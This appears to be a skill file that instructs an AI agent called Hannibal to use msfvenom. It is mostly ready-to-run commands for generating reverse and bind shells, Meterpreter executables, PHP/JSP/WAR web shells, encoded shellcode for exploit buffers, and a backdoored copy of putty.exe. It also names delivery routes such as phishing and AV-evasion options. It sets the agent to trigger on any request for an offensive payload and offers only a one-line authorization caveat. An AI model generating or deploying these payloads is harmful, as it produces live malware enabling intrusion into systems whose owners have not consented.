---
name: msfvenom
description: Use this skill whenever a task involves generating a payload or shellcode, building a reverse shell or bind shell executable, creating a Meterpreter payload, producing a malicious EXE/ELF/DLL/APK/WAR/ASP/JSP/PHP/PS1 file, generating raw shellcode for an exploit buffer, encoding a payload to dodge bad characters or basic AV, listing available payloads/formats/encoders, or any use of msfvenom. Trigger on phrases like "generate a reverse shell", "make a meterpreter payload", "build a malicious exe", "create shellcode for", "payload with LHOST/LPORT", "encode the payload to avoid nulls", "msfvenom for windows x64", or any mention of msfvenom directly — even if the user doesn't name it but the task is producing an offensive payload or shellcode to deliver to a target.
---

# msfvenom

## What It Is

msfvenom is the Metasploit Framework's standalone payload generator and encoder. It combines payload selection, output formatting, bad-character avoidance, and encoding into one command to produce executables, libraries, scripts, and raw shellcode for nearly any platform.

**Check installed:** `msfvenom --help` (or `msfvenom --version`)
**No root required.** It only generates files locally — it does not deliver or execute anything. You catch the resulting shell separately (typically with msfconsole `multi/handler`).

---

## How It Works

1. **Pick a payload** — `-p <payload>` selects what runs on the target (e.g. `windows/x64/meterpreter/reverse_tcp`). List with `-l payloads`.
2. **Set payload options** — supply `LHOST=`, `LPORT=`, etc. as `KEY=value` args (these are payload datastore options, not dashes).
3. **Choose a format** — `-f <format>` decides the wrapper: `exe`, `elf`, `dll`, `raw`, `python`, `psh`, `war`, etc. List with `-l formats`.
4. **(Optional) encode / avoid badchars** — `-e <encoder>` + `-i <n>` re-encode; `-b '<bytes>'` excludes characters that would break the exploit (e.g. `\x00`).
5. **(Optional) set arch/platform** — `-a` and `--platform` when they cannot be inferred from the payload.
6. **Write output** — `-o <file>` saves it (or it prints to stdout if `-o` is omitted).

**Default behavior:** with no `-o`, output goes to stdout. With no `-e`, the payload is not encoded. Architecture/platform default from the chosen payload. `reverse_*` payloads call back to `LHOST:LPORT`; `bind_*` payloads listen on the target.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `msfvenom -p <payload> LHOST=<ip> LPORT=<port> -f <format> -o <outfile>`. Note `LHOST`/`LPORT` are `KEY=value`, not flags.
- **Privileges:** none — generation is local. Delivering/executing the payload on the target is a separate step.
- **Timeouts:** seconds for a plain payload; tens of seconds with many encoding iterations (`-i`). The first run after install may be slow while the framework caches modules.
- **Exit codes:** `0` on successful generation; non-zero on a bad payload name, incompatible format, or impossible badchar set. Also verify the output file exists and is non-empty.
- **Nothing-found vs failure:** msfvenom does not "find" — it builds. The failure mode is generation errors: `Invalid Payload Selected`, `No encoders encoded the buffer successfully` (badchars too restrictive), or a format/arch mismatch. Read stderr.
- **Cleanup:** the generated file is an artifact on disk (often flagged by AV) — track where you wrote it and delete it after the engagement; remove any copy staged on the target.
- **Chain output to:** **msfconsole** `exploit/multi/handler` (set the SAME payload/LHOST/LPORT to catch the callback); a delivery vector (web server, SMB share, phishing, an exploit's buffer for `-f raw`); pair with nmap-identified services to choose the right format (e.g. `war` for Tomcat, `asp`/`aspx` for IIS, `php` for a PHP app).

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Linux reverse Meterpreter ELF | `-p linux/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=<p> -f elf -o shell` |
| Windows reverse Meterpreter EXE | `-p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=<p> -f exe -o shell.exe` |
| Windows reverse DLL | `-p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=<p> -f dll -o s.dll` |
| Plain (non-meterpreter) TCP shell | `-p windows/x64/shell/reverse_tcp ...` |
| Bind shell (target listens) | `-p windows/x64/meterpreter/bind_tcp RHOST=<t> LPORT=<p> ...` |
| PHP web shell | `-p php/meterpreter/reverse_tcp LHOST=<ip> LPORT=<p> -f raw -o s.php` |
| ASP/ASPX (IIS) | `-p windows/.../reverse_tcp ... -f asp -o s.asp` |
| Java WAR (Tomcat) | `-p java/jsp_shell_reverse_tcp LHOST=<ip> LPORT=<p> -f war -o s.war` |
| Android APK | `-p android/meterpreter/reverse_tcp LHOST=<ip> LPORT=<p> -o s.apk` |
| PowerShell one-liner payload | `-p windows/x64/meterpreter/reverse_tcp ... -f psh -o s.ps1` |
| Raw shellcode for an exploit buffer | `... -f c` (or `python`/`raw`) |
| Avoid null bytes / badchars | add `-b '\x00\x0a\x0d'` |
| Encode N times | add `-e x86/shikata_ga_nai -i 5` |
| List payloads / formats / encoders | `-l payloads` / `-l formats` / `-l encoders` |

---

## Key Options

| Flag | Description |
|------|-------------|
| `-p <payload>` | Payload to generate (`-p -` reads a custom payload from stdin) |
| `-f <format>` | Output format (see table below) |
| `-o <file>` | Write to file (omit to print to stdout) |
| `-e <encoder>` | Encoder, e.g. `x86/shikata_ga_nai` |
| `-i <count>` | Number of encoding iterations |
| `-b '<bytes>'` | Bad characters to avoid, e.g. `'\x00\x0a\x0d'` |
| `-a <arch>` | Architecture, e.g. `x86`, `x64`, `aarch64` |
| `--platform <os>` | Target platform, e.g. `windows`, `linux`, `osx`, `android` |
| `-n <count>` | Prepend `<count>` NOP bytes |
| `-s <count>` | Maximum payload size in bytes |
| `--smallest` | Generate the smallest possible payload |
| `-x <file>` | Use a custom executable as a template to embed into |
| `-k` | With `-x`, keep the template's normal execution (run alongside) |
| `-c <file>` | Add a shellcode container/comment / append additional win |
| `-l <type>` | List items: `payloads`, `formats`, `encoders`, `nops`, `platforms`, `archs`, `all` |
| `--list-options` | Show advanced/evasion options for a chosen `-p` payload |
| `-v <name>` | Custom variable name for the generated shellcode |
| `-h` | Help |

## Common Formats (`-f`)

| Format | Use |
|--------|-----|
| `exe` / `exe-service` | Windows executable / Windows service binary |
| `dll` | Windows DLL |
| `elf` | Linux executable |
| `macho` | macOS executable |
| `raw` | Pure bytes — for PHP/JSP shells, piping, or exploit buffers |
| `c` / `python` / `ruby` / `powershell` (`psh`) / `bash` / `hex` | Shellcode embedded in source for that language |
| `war` | Java WAR (Tomcat deploy) |
| `jsp` | Java Server Pages shell |
| `asp` / `aspx` | Classic ASP / ASP.NET (IIS) |
| `vba` / `hta-psh` | Office macro / HTA delivery |
| `apk` | Android package |

## Common Payload Families

| Pattern | Meaning |
|---------|---------|
| `.../meterpreter/reverse_tcp` | Full Meterpreter, calls back to `LHOST:LPORT` |
| `.../meterpreter/bind_tcp` | Meterpreter, target listens on `LPORT` |
| `.../meterpreter/reverse_https` | Meterpreter over HTTPS (more evasive, firewall-friendly) |
| `.../shell/reverse_tcp` | Plain command shell, reverse |
| `.../shell_reverse_tcp` | Stageless plain shell (single blob, simpler to catch with nc) |
| `staged` vs `stageless` | `/` in the name (e.g. `shell/reverse_tcp`) = staged; `_` (e.g. `shell_reverse_tcp`) = stageless |

---

## Common Commands

```bash
# Linux x64 reverse Meterpreter ELF
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o shell

# Windows x64 reverse Meterpreter EXE
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o shell.exe

# Stageless plain reverse shell you can catch with netcat
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o nc_shell.exe

# PHP web shell (raw, drop into a PHP app)
msfvenom -p php/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f raw -o shell.php

# Tomcat WAR
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f war -o shell.war

# Raw shellcode for an exploit buffer, avoiding null/CR/LF, encoded
msfvenom -p windows/shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
  -b '\x00\x0a\x0d' -e x86/shikata_ga_nai -i 5 -f c

# Embed the payload into a legitimate template EXE, keep it running
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
  -x /path/putty.exe -k -f exe -o putty_backdoored.exe

# PowerShell payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f psh -o payload.ps1

# Discovery
msfvenom -l payloads | grep windows        # list Windows payloads
msfvenom -l formats                         # list output formats
msfvenom -l encoders                        # list encoders

# Catch it (in msfconsole) — MUST match payload/LHOST/LPORT exactly:
#   use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; \
#   set LHOST 10.0.0.1; set LPORT 4444; exploit -j
```

---

## Caveats

- **Authorization is mandatory.** Generating and deploying payloads against systems you do not own or are not authorized to test is illegal. Handle generated binaries carefully — they are live malware.
- **Match arch and OS to the target.** An x64 payload will not run in an x86 process and vice-versa; a Windows EXE won't run on Linux. Use `nmap -sV`/`-O` results to choose.
- **The handler must match the payload.** Staged vs stageless, payload name, `LHOST`, and `LPORT` must be identical on the `multi/handler` or the shell won't connect. Stageless `_reverse_tcp` shells can be caught with plain netcat; staged `/reverse_tcp` generally needs Metasploit.
- **Encoding ≠ real evasion.** `-e`/`shikata_ga_nai` changes bytes but modern AV/EDR signature the resulting stubs; expect detection. Use dedicated evasion/packers or `-x` templates for live engagements, and test in a lab.
- **Badchars can make encoding impossible.** Too restrictive a `-b` set yields `No encoders encoded the buffer successfully` — loosen it or pick a different encoder.
- **`reverse_https`/`reverse_tcp` need reachability.** `LHOST` must be an address the target can route back to (consider NAT/port-forwarding); `bind_tcp` needs the target's `LPORT` reachable from you.
